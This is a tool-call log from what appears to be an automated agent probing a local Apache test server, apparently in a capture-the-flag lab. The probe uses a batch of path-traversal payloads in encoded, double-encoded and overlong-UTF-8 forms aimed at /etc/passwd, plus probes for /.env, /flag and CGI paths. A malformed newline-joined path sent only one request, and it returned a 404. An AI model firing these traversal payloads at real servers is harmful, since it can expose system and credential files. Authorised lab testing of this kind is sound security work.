# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-11
- **Identifier**: apache_uri_traversal_cgi_probe
- **Call ID**: 3IfmBGks5eRlCVw27XznXvSenbb

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 8
delay-seconds: 0
https: "no"
max-body-size: 1024
method: GET
paths: \n/../etc/passwd\n/./etc/passwd\n/%2e%2e/etc/passwd\n/%2e%2e%2fetc/passwd\n/..%2f/etc/passwd\n/var/www/html/post.php\n/cgi-bin/\n/cgi-bin/test\n//post.php\n//post.php?id=EternalBlue\n/post.php/.?id=EternalBlue\n/post.php..;/\n/..%252f..%252fetc/passwd\n/%c0%ae%c0%ae/etc/passwd\n/flag\n/flag.txt\n/.env\n
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/../etc/passwd\n/./etc/passwd\n/%2e%2e/etc/passwd\n/%2e%2e%2fetc/passwd\n/..%2f/etc/passwd\n/var/www/html/post.php\n/cgi-bin/\n/cgi-bin/test\n//post.php\n//post.php?id=EternalBlue\n/post.php/.?id=EternalBlue\n/post.php..;/\n/..%252f..%252fetc/passwd\n/%c0%ae%c0%ae/etc/passwd\n/flag\n/flag.txt\n/.env\n -> Status: 404, Size: 274 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3020478455.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/../etc/passwd\n/./etc/passwd\n/%2e%2e/etc/passwd\n/%2e%2e%2fetc/passwd\n/..%2f/etc/passwd\n/var/www/html/post.php\n/cgi-bin/\n/cgi-bin/test\n//post.php\n//post.php?id=EternalBlue\n/post.php/.?id=EternalBlue\n/post.php..;/\n/..%252f..%252fetc/passwd\n/%c0%ae%c0%ae/etc/passwd\n/flag\n/flag.txt\n/.env\n
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:10:59 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/../etc/passwd\n/./etc/passwd\n/%2e%2e/etc/...   404      274       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
